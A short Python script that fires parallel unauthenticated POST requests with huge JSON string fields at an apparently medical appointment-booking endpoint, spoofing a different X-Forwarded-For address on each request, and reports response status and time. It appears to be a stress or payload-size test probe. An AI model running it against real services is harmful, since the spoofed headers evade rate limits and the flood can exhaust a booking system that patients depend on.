#!/usr/bin/env python3
"""Sends N parallel requests without sign-in, each a JSON body with one huge string, and reports status and time.
  python3 -I bigbody.py <url> <chars-per-string> <parallel> [field]"""
import http.client, sys, threading, time, urllib.parse
u = urllib.parse.urlparse(sys.argv[1]); size = int(sys.argv[2]); par = int(sys.argv[3])
fields = (sys.argv[4] if len(sys.argv) > 4 else "name").split(",")
big = "a" * size
extra = "".join('"%s":"%s",' % (f, big) for f in fields)
body = ('{"doctorId":"00000000-0000-0000-0000-000000000000","date":"2026-12-28","time":"10:00",' + extra +
        '"phone":"9876543210","age":30,"gender":"MALE","consent":true}').encode()
res = []
def go(i):
    t = time.time()
    try:
        c = http.client.HTTPConnection(u.hostname, u.port, timeout=300)
        c.request("POST", u.path, body, {"Content-Type": "application/json", "X-Forwarded-For": f"203.0.113.{i}"})
        r = c.getresponse(); txt = r.read()[:120]
        res.append((r.status, round(time.time() - t, 2), txt))
    except Exception as e:
        res.append(("ERR", round(time.time() - t, 2), str(e)[:80]))
ts = [threading.Thread(target=go, args=(i,)) for i in range(par)]
[t.start() for t in ts]; [t.join() for t in ts]
for r in res: print(r)
